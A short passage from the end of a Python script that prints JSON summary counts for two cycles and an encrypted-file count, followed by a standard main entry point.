    print(json.dumps({"cycle_01": m1["counts"], "cycle_02": m2["counts"], "encrypted": m1["encrypted_file_count"]}))


if __name__ == "__main__":
    main()
